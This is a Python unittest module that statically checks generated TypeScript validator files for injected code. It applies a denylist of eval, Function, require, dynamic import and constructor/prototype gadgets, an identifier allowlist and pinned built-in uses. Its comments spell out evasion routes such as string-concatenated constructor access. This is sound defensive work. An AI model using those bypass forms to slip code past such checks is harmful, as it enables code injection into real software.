"""Independent standard-library check of apps/dashboard/src/lib/contract/generated/ (WALKTHROUGH 2.3).

Run: python3 -I -B -m unittest discover -s docs/prds/spikes/m/ui-contract/harness -p test_generated.py

generated/ is outside the Sonar scan, so it must hold generator output and nothing else, and nothing in it may be able to run code the
generators did not put there. The TypeScript side checks this with `run.sh write-validators --check` and `write-types --check`, which
regenerate the files and compare bytes, and with string tripwires inside the generator. The first needs the node harness, which hosted CI does not have. This test (a Suite of
tools/ci/run.py) uses only the Python standard library, reads the committed files, and does not import or run the generators, so it is a
second, independent line that hosted CI runs.

What it proves, and what it does not:
- It proves which files are in generated/: the manifest the generators write names them, and the folder holds exactly those and the
  manifest, each a regular file (checked with lstat, so a symlink, a directory or a special file is refused), with none missing.
- It proves the committed files carry the DIGEST of contract/schema/DIGEST, import only the vendored ../ucs2length, stay under the byte
  budget, use no identifier that is not on the allowlist, and that types.ts only declares the names the schema gives. In the validators it
  refuses these lexical patterns: require, eval, Function, an import call, a timer, a from clause or re-export, and, outside string literals,
  the text `constructor`, `prototype` (except the one read Object.prototype.hasOwnProperty), `__proto__` and the `__define/lookupGetter/Setter__`
  hooks (each matched as a whole token, so a property `prototype_id` is fine), an assignment to, or an increment of, a member of anything but the
  roots Ajv writes (validate<N>, evaluated<N>, vErrors), a destructuring target (`] =`, `} =` outside the one function signature), a `for` head
  that is not one Ajv writes, and any use of Object, Array or RegExp other than the pinned `members` of the list (Object.keys, Object.assign,
  Object.freeze, Object.create, the read Object.prototype.hasOwnProperty, Array.isArray), with the arguments of assign, freeze and create
  pinned (Object.assign(propsN | Object.create(null), ...), Object.freeze(Object.assign(Object.create(null), ...)), Object.create(null)), and
  RegExp only as `new RegExp(`. So `Object.defineProperty`, `Object.setPrototypeOf`, `Object.assign(Array, ...)` and an alias of Object are closed.
  The structure is read in one pass over the tokens: every `{` is a statement block (after the signature, a for head or an if at the start of a statement, or else) or an
  object literal (after `=`, `[`, `,`, `:` or `||`); an object entry is `key: value` or a shorthand key, so no method, getter, setter, computed key or generator can bind a
  parameter; a `:` is a ternary's or an object entry's, never a label; and `new RegExp(` is written with single spaces.
  Member access and assignment are an allow-list: a `.` is only between a name (or the `]` of a pinned bracket) and a name with no space around it, a `[` after a name,
  `]`, `)` or `}` is only a pinned access that follows its name directly, a `function` keyword is only the one signature at the start of a line, a bare name is
  assigned, compounded or stepped only if the module declares it with let, const or var, isNaN and isFinite are only called on the input, labels are refused, and
  so is any character outside printable ASCII outside a string literal.
  It also refuses an arrow function and a method shorthand (both bind parameters), checks every declarator of a const, let or var (not only the first) and
  refuses a pattern in any position, and pins computed keys: the only bracket accesses are `data[iN]` / `dataN[iN]` and `schemaN.oneOf[N]`, the `for` heads are
  pinned whole (the key loop over `Object.keys(data)` and the counted loop over `len`), and a loop variable is never declared or written outside its head, so
  no key can be a string the module built (`data[k][k]("...")` with `k = "constr" + "uctor"`). A `validateN` can only be a function declaration (it is never
  declared as a variable or assigned), so `validateN.errors` and `validateN.evaluated` are properties of a function the module declares, and none of the five
  assignable member targets is a member of `Object`, `Array` or any built-in. Every pinned right-hand side is compared as the whole statement, up to its `;`
  (`props9 = true || Object.assign(...)` and `props9 = validate1.evaluated.props, Object.defineProperty(...)` are refused), and so are the arguments of
  `Object.keys`, `Array.isArray`, `funcN.call` and `funcN`; the dispatch tables are whole statements. It also pins the forms Ajv writes for the variables built on a built-in: `propsN =` is `true`, `validateN.evaluated.props` or `propsN || {}`; `evaluatedN =` is
  `validateN.evaluated`; `evaluatedN.props =` and `.items =` are `undefined` or `propsN`; `validateN.evaluated =` is a small object of booleans; `funcN` appears only
  in its declaration and as `funcN.call(` or `funcN(`; and the only member assignments allowed are those five targets.
- It does NOT prove that the bytes of a file came from the generator, it does NOT prove there is no aliasing route to a built-in (it pins the forms
  Ajv emits and cannot show that no other form reaches one), and it does NOT prove there is no way to the function constructor: it
  refuses the lexical ways it knows, and string concatenation (`["constr"+"uctor"]`) is not one it can see. Any other edit inside generated
  code that passes all of the above, a validator body changed to `return true` for one, or tampering that slips past the lexical rules,
  is caught only by `--check` at the exact head. Running `--check` at the exact head is a written merge condition; hosted CI cannot run it.

The rules are also held to a broad scratch schema (harness/broad-fixture/: every shape of the portable subset, such as an inline `items` of each type, nested
arrays, a oneOf and a long enum inside an array, long unions, nested closed objects). The TypeScript spec broad.spec.ts renders it with both generators and fails if
the committed copy is stale, and `run.sh write-broad-fixture` writes it, with `.txt` added to the generated .ts names so no scanner reads them as source); the test here runs these rules over the committed copy, so a form Ajv emits for a legitimate schema but the pins do not allow is found.

Three layers, and what each does not do:
- The denylist is a string check. It cannot see through string concatenation (`x["constr"+"uctor"]`, `globalThis["Fun"+"ction"]`), and a
  comment can stand wherever a pattern allows whitespace (`import/**/(...)`). So the validators check also strips the double-quoted
  literals from the body and refuses any `/`, `'`, backtick, `"` or backslash left, the text `import` even fused into a word, and any
  export that is not `export const`. Ajv's output has none of these (if Ajv ever emits a regex literal or a division, this fails on purpose).
- The identifier allowlist (contract/generated-identifiers.json, the one list the TypeScript generator also reads) refuses any free
  identifier that is not a generated local, a fixed name, a keyword Ajv uses or a derived export name. It blocks new globals (`fetch`,
  `globalThis`, `window`, `Reflect`, `Promise`, `await`) and a declaration that shadows one, and a ternary or a spread does not hide one (a
  key is a `name:` after `{` or `,`, a member follows a single dot). It checks names only, and it checks its own list on every use: a locals
  entry must be a literal prefix then \\d+, and the five fixed groups (names, globals, keywords, declared, members) must equal their pinned contents (a constant here and one in the TypeScript
  generator), so adding `top` or `open` takes a change to the JSON and to both suites. With only Object, Array and RegExp reachable, a hand
  edit can still turn a validator into `return true` or use their methods in a way the lexical rules do not name; the text rules above close
  the constructor, prototype and built-in assignment routes, and only `--check` closes the rest.
- The CSP (`script-src 'self'`, no `unsafe-eval`) blocks only the eval family: eval, `new Function`, and string timers, and only in a browser.
  Specs, a build and a prerender run under Node, where there is no CSP, so a way to the function constructor is not stopped there by it.
  It does not stop code that uses no eval, and it does not stop an edit that uses only names already in the file.
Any other edit inside generated code that passes all of the above, for example a validator body changed to `return true`, is caught only by
`--check` at the exact head, which regenerates the files and compares bytes. Hosted CI cannot run `--check`, so running it at the exact head is a
written merge condition.
"""

import functools
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))  # -I leaves the script directory off the path: copy_back sits beside this file

# This file sits at docs/prds/spikes/m/ui-contract/harness/ in the repository.
ROOT = Path(__file__).resolve().parents[6]
CONTRACT = ROOT / "apps" / "dashboard" / "src" / "lib" / "contract"
FIXTURE = Path(__file__).resolve().parent / "broad-fixture"
MANIFEST = "manifest.json"
BUDGET = 1_800_000  # codegen.ts MAX_GENERATED_BYTES; the Sonar consumer's per-file cap is 2,000,000
GENERATED_NAME = re.compile(r"[a-z0-9][a-z0-9-]*\.ts\Z")
TYPE_NAME = re.compile(r"[A-Z][A-Za-z0-9]*")
DIGEST_LINE = re.compile(r"[0-9a-f]{64}\n\Z")
HEADER = re.compile(r"\A// Generated by contract/codegen-(?:types|validators)\.ts from contract/schema/ \(DIGEST ([0-9a-f]{64})\)")
SCHEMA_DIGEST = re.compile(r'^export const SCHEMA_DIGEST = "([0-9a-f]{64})";$', re.M)
IMPORT_LINE = re.compile(r'^import (func[0-9]+) from "\.\./ucs2length";$')
ANY_IMPORT = re.compile(r"^\s*import\b", re.M)
# (label, the word every match starts with, the pattern). The files are megabytes, so each word is found with str.find and only the
# places it occurs are matched, anchored at the word.
DENIED = (
    ("require(", "require", re.compile(r"\brequire\s*\(")),
    ("eval(", "eval", re.compile(r"\beval\s*\(")),
    ("Function(", "Function", re.compile(r"\bFunction\s*\(")),
    ("import(", "import", re.compile(r"\bimport\s*\(")),
    ("a constructor gadget", "constructor", re.compile(r"constructor[\"'`\]\s]*[.\[]\s*[\"'`]?constructor|constructor[\"'`\]\s]*\(")),
    ("a from clause", "from", re.compile(r"\bfrom\s*[\"'`]")),
    ("a re-export", "export", re.compile(r"\bexport\s*[*{]")),
    ("setTimeout or setInterval", "setTimeout", re.compile(r"\bsetTimeout\s*\(")),
    ("setTimeout or setInterval", "setInterval", re.compile(r"\bsetInterval\s*\(")),
    ("a reference to the ajv package", "ajv/dist", re.compile(r"ajv/dist")),
)
STRING_LITERAL = re.compile(r'"(?:[^"\\\n]|\\.)*"')
# The line grammar of types.ts, over a line whose string literals are replaced by "". A line is blank, a comment, a head
# (export type NAME =[ TYPE] or export interface NAME {), a property (indent, a name or "", optional ?, colon, optional TYPE), a union row
# (indent, |, TYPE) or a closing brace. TYPE has no [ ] ( ) . = $ ` or /, a - only directly before a digit (never --), and at most one ;, at
# the end. Head names are pinned to the names the schema gives (derived from schema/index.json, not from the generated manifest).
TYPE = r'(?:[A-Za-z0-9 {}<>|,"]|-(?=[0-9]))*;?'
HEAD_TYPE = re.compile(rf"export type ([A-Z][A-Za-z0-9]*) =(?: {TYPE})?")
HEAD_INTERFACE = re.compile(r"export interface ([A-Z][A-Za-z0-9]*) \{")
PROPERTY = re.compile(rf" +(?:[A-Za-z_][A-Za-z0-9_]*|\"\")\??:(?: {TYPE})?")
UNION_ROW = re.compile(rf" +\| {TYPE}")
CLOSER = re.compile(r" *\}>*;?")
WORDS = {"export", "type", "interface", "Array", "Record", "string", "number", "boolean", "null", "never", "true", "false"}
WORD = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")


# The identifier allowlist. The list is contract/generated-identifiers.json, hand-written and read here and by the TypeScript generator, so one list
# serves both checks. A free identifier is one not after a dot and not an object key before a colon.
IDENTIFIER = re.compile(r"(?<![A-Za-z0-9_$])[A-Za-z_$][A-Za-z0-9_$]*")
# A locals entry is a literal lower-case prefix, optionally after an underscore, then \d+ (the text, e.g. validate\d+); nothing broader.
LOCAL_SHAPE = re.compile(r"_?[a-z]+\\d\+")
# The exact contents of the five fixed groups of the list (names, globals, keywords, declared, members). A denylist of dangerous globals is never
# complete (`top`, `open` and `Image` are reachable too), so the groups are pinned: any addition or removal fails until this constant changes too.
# The TypeScript generator keeps its own copy (PINNED_LISTS in codegen-validators.ts) and a test compares the two. `locals` is only shaped.
PINNED_LISTS = {
    "names": ("data", "vErrors", "errors", "instancePath", "parentData", "parentDataProperty", "rootData", "dynamicAnchors", "SCHEMA_DIGEST", "requestValidators", "responseValidators", "eventValidators", "errorValidator",),
    "globals": ("Object", "Array", "RegExp", "isFinite", "isNaN", "undefined",),
    "keywords": ("if", "else", "const", "let", "var", "function", "for", "of", "break", "return", "typeof", "new", "export", "true", "false", "null",),
    "declared": ("vErrors", "errors", "SCHEMA_DIGEST", "requestValidators", "responseValidators", "eventValidators", "errorValidator",),
    "members": ("Object.keys", "Object.assign", "Object.freeze", "Object.create", "Object.prototype.hasOwnProperty", "Array.isArray",),
}
FUNCTION_NAME = re.compile(r"(?<![\w$])function\s+([A-Za-z_$][A-Za-z0-9_$]*)")
DECLARATION = re.compile(r"(?<![\w$])(?:const|let|var)\s+")
# The one signature Ajv writes, at the start of a line: a function keyword anywhere else (an expression, a statement after something else) is not a validator and is refused.
SIGNATURE = re.compile(r"^function validate[0-9]+\(data, \{instancePath= 0 , parentData, parentDataProperty, rootData=data, dynamicAnchors=\{\}\}=\{\}\)\{", re.M)
IDENTIFIER_LIST = "generated-identifiers.json"
# Words that give a way to the function constructor or to a prototype: refused as text outside a string literal, member positions included. Ajv emits
# none of them, except the read Object.prototype.hasOwnProperty that its ownProperties option writes (the one exception, unless it is assigned to).
BANNED_WORDS = ("constructor", "__proto__", "prototype", "__defineGetter__", "__defineSetter__", "__lookupGetter__", "__lookupSetter__")
ALLOWED_READ = re.compile(r"\bObject\.prototype\.hasOwnProperty\b(?!\s*=(?!=))")
# Ajv assigns only these members, whole: validate12.errors, validate12.evaluated, evaluated3.props, evaluated3.items, vErrors.length; never to a global,
# an alias such as func9, or data. It also never increments or decrements a member.
ASSIGNABLE_TARGET = re.compile(r"validate[0-9]+\.(?:errors|evaluated)|evaluated[0-9]+\.(?:props|items)|vErrors\.length")
ASSIGNMENT = r"(?:\*\*|<<|>>>?|&&|\|\||\?\?|[-+*/%&|^])?=(?![=>])"
# `] =` and `} =` end a destructuring target ([Array.isArray] = [isNaN], ({a: Array.isArray} = {a: isNaN})); Ajv writes none outside its one signature.
DESTRUCTURING_TARGET = re.compile(r"[\]}]\s*=(?![=>])")
# Every for head Ajv writes, whole up to its `{`: the key loop over the input's own keys, or the counted loop over an array. The iterated expression is pinned
# too (`for (const key0 of ["constructor"])` would make a computed key a built string); the counter starts at 0 and is len long.
LOOP_HEAD = r"for\((?:const key[0-9]+ of Object\.keys\(data[0-9]*\)|let i[0-9]+=0; i[0-9]+<len[0-9]+; i[0-9]+\+\+)\)\{"
FOR_HEAD = re.compile(LOOP_HEAD)
# The pinned arguments of the built-in calls Ajv writes: Object.assign(Array, ...) and Object.freeze(Array) would mutate a global.
ARGUMENT_PINS = {
    "Object.keys": re.compile(r"\(data[0-9]*\)"),
    "Array.isArray": re.compile(r"\(data[0-9]*\)"),
    "Object.assign": re.compile(r"\((?:props[0-9]+, props[0-9]+\)|Object\.create\(null\), \{)"),
    "Object.freeze": re.compile(r"\(Object\.assign\(Object\.create\(null\), \{"),
    "Object.create": re.compile(r"\(null\)"),
    # the one read: `const func9 = Object.prototype.hasOwnProperty;`, the only place a built-in is held in a variable
    "Object.prototype.hasOwnProperty": re.compile(r";"),
}
# The built-ins Ajv holds in a variable, and the objects it builds on them, are only ever assigned the forms it writes, so a variable cannot be pointed at
# func0 (the hasOwnProperty function that .call runs through) or at another built-in: `props9 = func0; Object.assign(props9, {call: f})`, or
# `validate9.evaluated = {props: func0}`. Measured on Ajv 8.20.0: propsN = is true, validateN.evaluated.props or `propsN || {}`; evaluatedN = is validateN.evaluated;
# evaluatedN.props = is undefined or propsN; evaluatedN.items = is undefined; validateN.evaluated = is an object of two or three boolean members; and funcN appears
# only in its one declaration, as funcN.call( (hasOwnProperty) and as funcN( (the imported length function).
ASSIGN_OP = r"(?:\*\*|<<|>>>?|&&|\|\||\?\?|[-+*/%&|^])?=(?![=>])"
PINNED_ASSIGNMENTS = (
    ("data", re.compile(r"(?!)")),
    (r"data[0-9]+", re.compile(r"\s*data[0-9]*(?:\.\w+|\[i[0-9]+\])\s*;")),
    (r"len[0-9]+", re.compile(r"\s*data[0-9]*\.length\s*;")),
    ("vErrors", re.compile(r"\s*(?:null|\[err[0-9]+\]|vErrors === null \? validate[0-9]+\.errors : vErrors\.concat\(validate[0-9]+\.errors\))\s*;")),
    ("errors", re.compile(r"\s*(?:vErrors\.length|[0-9]+|_errs[0-9]+)\s*;")),
    (r"validate[0-9]+\.errors", re.compile(r"\s*(?:vErrors\s*;|\[\{)")),
    (r"validate[0-9]+", re.compile(r"(?!)")),
    (r"props[0-9]+", re.compile(r"\s*(?:true|validate[0-9]+\.evaluated\.props|props[0-9]+ \|\| \{\})\s*;")),
    (r"evaluated[0-9]+", re.compile(r"\s*validate[0-9]+\.evaluated\s*;")),
    (r"evaluated[0-9]+\.props", re.compile(r"\s*(?:undefined|props[0-9]+)\s*;")),
    (r"evaluated[0-9]+\.items", re.compile(r"\s*undefined\s*;")),
    (r"validate[0-9]+\.evaluated", re.compile(r"\s*\{ 0 :(?:true|false)(?:, 0 :(?:true|false)){1,2}\}\s*;")),
)
BUILTIN_ROOT = re.compile(r"(?<![A-Za-z0-9_$.])(Object|Array|RegExp)\b")


# The structure of the text, in one pass over its tokens. Every `{` is a statement block or an object literal, and nothing else: a block follows the signature, the
# `)` of a `for` head or of an `if` at the start of a statement, or `else`; an object literal follows one of `=`, `[`, `,`, `:` and `||`, which are the only tokens Ajv
# writes before a `{` that opens an object. Inside an object literal an entry is `key: value` or a shorthand `key`, a key being a name or a number (a string key is a
# number once its literal is stripped); so a computed `[` key, a `*`, a key followed by `(` (a method), a getter, a setter or an async or generator method is refused.
# A `:` is a ternary's (after a `?`) or an object entry's; any other is a label or a `case`.
STRUCT_TOKEN = re.compile(SIGNATURE.pattern + r"|[A-Za-z_$][\w$]*|\d[\w.]*|\?\?=?|\|\||&&|\?\.|=>|\.\.\.|\S", re.M | re.A)
OBJECT_PREV = frozenset(("=", "[", ",", ":", "||"))
NAME_TOKEN = re.compile(r"[A-Za-z_$][\w$]*", re.A)


class Frame:
    """An open bracket: its kind (block, object, paren, bracket), for a paren what it opened after (if, for, other), the `?` still waiting for their `:`, and for an
    object the state of its entry (key, after a key, value) and the position of a key that is a name."""

    __slots__ = ("kind", "head", "pending", "expect", "key_at")

    def __init__(self, kind, head=""):
        self.kind, self.head, self.pending, self.expect, self.key_at = kind, head, 0, "key", -1


class Scan:
    def __init__(self):
        self.frames = [Frame("block")]
        self.prev = ""
        self.statement = True  # a statement may start here
        self.if_statement = False  # the last `if` started a statement
        self.closed = ""  # what the paren that closed last had opened after
        self.keys = set()  # where the names that are object keys start

    def close_object(self):
        self.frames.pop()
        self.statement = False

    def key_entry(self, top, token, at):
        """A token where an object expects a key: a name or a number, or the `}` that ends the object."""
        if token == "}":
            self.close_object()
            return None
        is_name = NAME_TOKEN.fullmatch(token) is not None
        if not is_name and not token[0].isdigit():
            return f"an object literal entry that is not a key (a computed [, a *, a spread or a {{ at the key): {token!r}"
        top.expect = "after"
        top.key_at = at if is_name else -1
        return None

    def after_key(self, top, token):
        """What follows a key: `:` and a value, or, after a name, a `,` or `}` (a shorthand entry). Nothing else: a `(` would be a method."""
        if token == ":":
            top.expect = "value"
            if top.key_at >= 0:
                self.keys.add(top.key_at)
            return None
        if token in (",", "}") and top.key_at >= 0:
            top.expect = "key"
            if token == "}":
                self.close_object()
            return None
        return f"an object literal key followed by {token!r}, not `:` (a method, a getter, a setter or an async or generator method; Ajv writes only `key: value` and shorthand keys)"

    def brace(self):
        """An opening `{`: a block after the signature, an if or for head, or else; an object literal after a token Ajv writes one after; nothing else."""
        if self.prev == ")" and self.closed not in ("if", "for"):
            return "a { after a ) that is not the signature, a for head or an if at the start of a statement (a function or method body, a while, a catch, a with)"
        if self.prev == "else" or self.prev == ")":
            self.frames.append(Frame("block"))
            self.statement = True
        elif self.prev in OBJECT_PREV:
            self.frames.append(Frame("object"))
            self.statement = False
        else:
            return f"a {{ after {self.prev!r}: it is neither a block nor an object literal in a form Ajv writes"
        return None

    def close(self, token):
        """A closing `)`, `]` or `}`, which must close the bracket it matches."""
        top = self.frames[-1]
        want = {")": ("paren",), "]": ("bracket",), "}": ("block", "object")}[token]
        if len(self.frames) == 1 or top.kind not in want:
            return f"a {token} that closes nothing, or the wrong bracket"
        self.frames.pop()
        self.closed = top.head
        self.statement = top.kind == "block" or (top.kind == "paren" and top.head in ("if", "for"))
        return None

    def paren_head(self):
        if self.prev == "if" and self.if_statement:
            return "if"
        return "for" if self.prev == "for" else "other"

    def punctuation(self, top, token):
        """The tokens that are not names or numbers, in a place where an object does not expect a key."""
        if token == "{":
            return self.brace()
        if token in (")", "]", "}"):
            return self.close(token)
        if token in ("(", "["):
            self.frames.append(Frame("paren", self.paren_head()) if token == "(" else Frame("bracket"))
        elif token == "?":
            top.pending += 1
        elif token == ":":
            if top.pending == 0:
                return "a label or case (a `name:` that starts a statement): Ajv writes none"
            top.pending -= 1
        elif token == ",":
            top.expect = "key"
        self.statement = token == ";"
        return None

    def feed(self, token, at):
        top = self.frames[-1]
        if token.startswith("function "):  # the one signature, its `{` included
            self.frames.append(Frame("block"))
            self.statement = True
            problem = None
        elif top.kind == "object" and top.expect == "key":
            problem = self.key_entry(top, token, at)
        elif top.kind == "object" and top.expect == "after":
            problem = self.after_key(top, token)
        elif token[0].isalpha() or token[0] in "_$" or token[0].isdigit():
            if token == "if":
                self.if_statement = self.statement
            self.statement = token == "else"
            problem = None
        else:
            problem = self.punctuation(top, token)
        self.prev = token
        return problem


def structure_scan(bare):
    """The first thing in BARE that is not a structure Ajv writes (or None), and where the names are that are object keys."""
    scan = Scan()
    for match in STRUCT_TOKEN.finditer(bare):
        problem = scan.feed(match.group(), match.start())
        if problem is not None:
            return problem, scan.keys
    return (None if len(scan.frames) == 1 else "a bracket that is never closed"), scan.keys


def free_identifiers(bare):
    """The free identifiers of BARE (string literals already stripped). Not free: a member name right after a single `.` (never after `...`), and an object key, a
    `name:` that structure_scan found at the key of an object literal (not a label, not a ternary's branch). So `x?globalThis:0`, `...globalThis` and `1?document:0`
    are free."""
    free = set()
    keys = structure_scan(bare)[1]
    for match in IDENTIFIER.finditer(bare):
        start = match.start()
        if bare[start - 1 : start] == "." and bare[start - 2 : start - 1] != ".":
            continue
        if start in keys and bare[match.end() : match.end() + 1] == ":":
            continue
        free.add(match.group())
    return free


def list_problems(lst):
    """What is wrong with the list itself: a locals entry that is not prefix\\d+, or a fixed group that is not its pinned contents."""
    out = [f"{IDENTIFIER_LIST}: the locals entry {json.dumps(e)} is not a lower-case prefix followed by \\d+" for e in lst["locals"] if not LOCAL_SHAPE.fullmatch(e)]
    for group, pinned in PINNED_LISTS.items():
        extra, missing = sorted(set(lst[group]) - set(pinned)), sorted(set(pinned) - set(lst[group]))
        if extra or missing or len(lst[group]) != len(pinned):
            out.append(f"{IDENTIFIER_LIST}: {group} is not its pinned contents (extra {json.dumps(extra)}, missing {json.dumps(missing)})")
    return out


def opens_for(bare, index):
    """True when the text before INDEX ends in `for(` (whitespace may stand around the paren): looked at from INDEX back, so a long text is not scanned for each declaration."""
    end = index
    while end > 0 and bare[end - 1].isspace():
        end -= 1
    if end == 0 or bare[end - 1] != "(":
        return False
    end -= 1
    while end > 0 and bare[end - 1].isspace():
        end -= 1
    return re.search(r"(?<![\w$])for\Z", bare[max(0, end - 4) : end]) is not None


def join_run(runs, depth, start, kind):
    """A run is the declarations that began at the same bracket depth and are still open: its base depth, where each declaration that has not met a comma began (and with
    which keyword), where the segment after the last comma began (the same for every declaration of the run), and the keywords of the run."""
    if runs and runs[-1]["base"] == depth:
        runs[-1]["firsts"].append((start, kind))
        runs[-1]["kinds"].add(kind)
    else:
        runs.append({"base": depth, "firsts": [(start, kind)], "shared": None, "kinds": {kind}})


def emit_run(run, end, out):
    """Each declarator is (start, end, kind): where it starts and ends in the text (never a copy of the text between), and the keyword of its statement."""
    out.extend((start, end, kind) for start, kind in run["firsts"])
    if run["shared"] is not None:
        out.extend((run["shared"], end, kind) for kind in sorted(run["kinds"]))
    run["firsts"] = []


def split_run(runs, depth, at, out):
    """A `,` at the depth of the top run ends its segment and starts the next."""
    if runs and runs[-1]["base"] == depth:
        emit_run(runs[-1], at, out)
        runs[-1]["shared"] = at + 1


def end_run(runs, depth, at, out):
    """A `;` or a closing bracket at the depth of the top run ends it."""
    if runs and runs[-1]["base"] == depth:
        emit_run(runs[-1], at, out)
        runs.pop()


def declarators(bare):
    """The declarators of every const, let and var statement as (start, end, kind), split at the commas outside brackets (the heads of for are pinned elsewhere and
    skipped), and whether a ( [ or { is still open inside a declaration at the end of the text. One pass over the text, each character visited once: a declaration nested in
    another is a run of its own and costs nothing per character. The end of the text ends every run, so an unclosed `const data(` ends the scan and is reported, never
    waited for."""
    out = []
    starts = [(m.end(), m.group().strip()) for m in DECLARATION.finditer(bare) if not opens_for(bare, m.start())]
    runs, depth, nxt = [], 0, 0
    for i, ch in enumerate(bare):
        while nxt < len(starts) and starts[nxt][0] == i:
            join_run(runs, depth, i, starts[nxt][1])
            nxt += 1
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            end_run(runs, depth, i, out)
            depth = max(0, depth - 1)
        elif ch == ";":
            end_run(runs, depth, i, out)
        elif ch == ",":
            split_run(runs, depth, i, out)
    for _, kind in starts[nxt:]:
        join_run(runs, depth, len(bare), kind)  # a declaration that begins at the very end is an empty declarator
    unclosed = bool(runs) and depth > runs[0]["base"]
    for run in reversed(runs):
        emit_run(run, len(bare), out)
    return out, unclosed


NAME_AT = re.compile(r"(\s*)([A-Za-z_$][\w$]*)", re.A)


def name_of(bare, start):
    """The name a declarator declares and how much space comes before it, matched at its start: the delimiter that ends a declarator is no name or space character,
    so the match cannot run past it. None when there is no plain name."""
    found = NAME_AT.match(bare, start)
    return None if found is None else (len(found.group(1)), found.group(2))


def declaration_problems(bare, locals_, declarable):
    """Every declarator, not only the first: a plain name that is a generated local or a declared export, never a loop variable or a function name, no pattern."""
    out = []
    declared, unclosed = declarators(bare)
    if unclosed:
        out.append("a const, let or var with a ( [ or { still open at the end of the text: the declaration never ends")
    for start, _, _ in declared:
        found = name_of(bare, start)
        name = None if found is None else found[1]
        if name is None:
            out.append("a const, let or var that does not declare a plain name (a destructuring pattern)")
        elif re.fullmatch(r"(?:key|i|validate)[0-9]+", name):
            out.append(f"a declaration of {name}: a loop variable or a function name is not declared as a variable")
        elif not locals_.match(name) and name not in declarable:
            out.append(f"a declaration of {name}, which is neither a generated local nor a declared export")
    return out


def identifier_problems(name, bare, identifiers, derived):
    """Names only, so a validator changed to `return true` passes it (only --check at the exact head catches that); the CSP blocks the eval
    family and this list blocks new globals. IDENTIFIERS is the text of the list file, DERIVED the validate_<file>_<def> export names."""
    lst = json.loads(identifiers)
    locals_ = re.compile("^(?:" + "|".join(lst["locals"]) + ")$", re.ASCII)
    fixed = set(lst["names"]) | set(lst["globals"]) | set(lst["keywords"])
    declarable = set(lst["declared"]) | set(derived)
    out = []
    unknown = sorted(n for n in free_identifiers(bare) if not locals_.match(n) and n not in fixed | set(derived))
    if "..." in bare:
        out.append(f"{name}: a spread or ... (Ajv emits none)")
    out += [f"{name}: {problem}" for problem in list_problems(lst)]
    if unknown:
        out.append(f"{name}: an identifier that is not on the list ({IDENTIFIER_LIST}): {', '.join(unknown)}")
    for m in FUNCTION_NAME.finditer(bare):
        if not locals_.match(m.group(1)) and m.group(1) not in declarable:
            out.append(f"{name}: a declaration of {m.group(1)}, which is neither a generated local nor a declared export")
    out += [f"{name}: {problem}" for problem in declaration_problems(bare, locals_, declarable)]
    if len(re.findall(r"\bfunction\b", bare)) != len(SIGNATURE.findall(bare)):
        out.append(f"{name}: a function that does not have the one signature Ajv writes")
    return out


def export_names(contract):
    """The validate_<file>_<def> names of every dispatch entry, from the schema (the generator's exportName)."""
    index = json.loads(regular_bytes(contract / "schema" / "index.json"))
    refs = [*index["dispatch"]["requests"].values(), *index["dispatch"]["responses"].values(), *index["dispatch"]["events"].values(), index["dispatch"]["errors"]]
    names = set()
    for ref in refs:
        file, _, fragment = ref.partition("#/$defs/")
        names.add("validate_" + re.sub(r"[^A-Za-z0-9]", "_", file.removesuffix(".schema.json")) + "_" + fragment)
    return names


def target_problems(name, bare):
    """Assignment targets that are not followed by a plain `=`: a destructuring target, and a for head that is not one Ajv writes."""
    out = []
    if DESTRUCTURING_TARGET.search(SIGNATURE.sub("", bare)):
        out.append(f"{name}: a ] or }} followed by = (a destructuring assignment target): Ajv writes none outside its one function signature")
    for match in re.finditer(r"\bfor\b", bare):
        if not FOR_HEAD.match(bare, match.start()):
            out.append(f"{name}: a for loop whose head is not one Ajv writes ({bare[match.start():match.start() + 40].strip()})")
    return out


# The whole calls of funcN: .call( on the input or a schema's properties with a literal or a loop key, and the imported length function on the input.
# The whole calls of funcN, as three small patterns: the length call, the .call with its subject taken as the run of name characters up to the comma, and the subject on its own.
LENGTH_CALL = re.compile(r"\(data[0-9]*\)")
PROPERTY_CALL = re.compile(r"\.call\(([\w$.\[\]]+), ( 0 |key[0-9]+)\)")
CALL_SUBJECT = re.compile(r"data[0-9]*|schema[0-9]+(?:\.\w+|\[[0-9]+\])*")


def is_func_call(rest):
    if LENGTH_CALL.match(rest):
        return True
    call = PROPERTY_CALL.match(rest)
    return call is not None and CALL_SUBJECT.fullmatch(call.group(1)) is not None


def alias_problems(name, bare):
    """No variable is pointed at a built-in: each pinned target is only assigned the forms Ajv writes, and funcN is only declared, .call-ed or called."""
    out = []
    for target, value in PINNED_ASSIGNMENTS:
        for match in re.finditer(r"(?<![A-Za-z0-9_$.])(" + target + r")\s*" + ASSIGN_OP, bare):
            rest = bare[match.end() : match.end() + 400]
            if not value.match(rest):
                out.append(f"{name}: an assignment to {match.group(1)} of a form Ajv does not write ({match.group().strip()}{rest[:30].splitlines()[0] if rest else ''})")
    for match in re.finditer(r"(?<![A-Za-z0-9_$.])func[0-9]+\b", bare):
        rest = bare[match.end() : match.end() + 400]
        declaration = rest.startswith(" = Object.prototype.hasOwnProperty;") and bare[max(0, match.start() - 8) : match.start()].endswith("const ")
        if not declaration and not is_func_call(rest):
            out.append(f"{name}: {match.group()} used other than as its declaration or as a call, {match.group()}.call( or {match.group()}( (an alias of a built-in or of the imported length function)")
    return out


def builtin_problems(name, bare, members):
    """Every use of Object, Array or RegExp is one Ajv writes: a member of the list, RegExp only as `new RegExp(`, the arguments of assign, freeze
    and create pinned. Object.defineProperty, Object.setPrototypeOf, Object.assign(Array, ...) and an alias such as `const f = Object;` are refused."""
    out = []
    for match in BUILTIN_ROOT.finditer(bare):
        root, after = match.group(1), bare[match.end() : match.end() + 400]
        if root == "RegExp":
            if not re.search(r"(?<![\w$.])new $", bare[max(0, match.start() - 40) : match.start()]) or not after.startswith("("):
                out.append(f"{name}: RegExp used other than as new RegExp(...)")
            continue
        chain = re.match(r"(?:\.[\w$]+)*", after, re.ASCII).group()
        member = root + chain
        if member not in members:
            out.append(f"{name}: {member} is not a built-in member Ajv writes")
        elif member not in ARGUMENT_PINS or not ARGUMENT_PINS[member].match(after[len(chain):]):
            out.append(f"{name}: {member}( with an argument Ajv does not write")
        elif member == "Object.prototype.hasOwnProperty" and not re.search(r"\bconst func[0-9]+ = $", bare[max(0, match.start() - 40) : match.start()]):
            out.append(f"{name}: {member} read other than in `const funcN = ...;`")
    return out


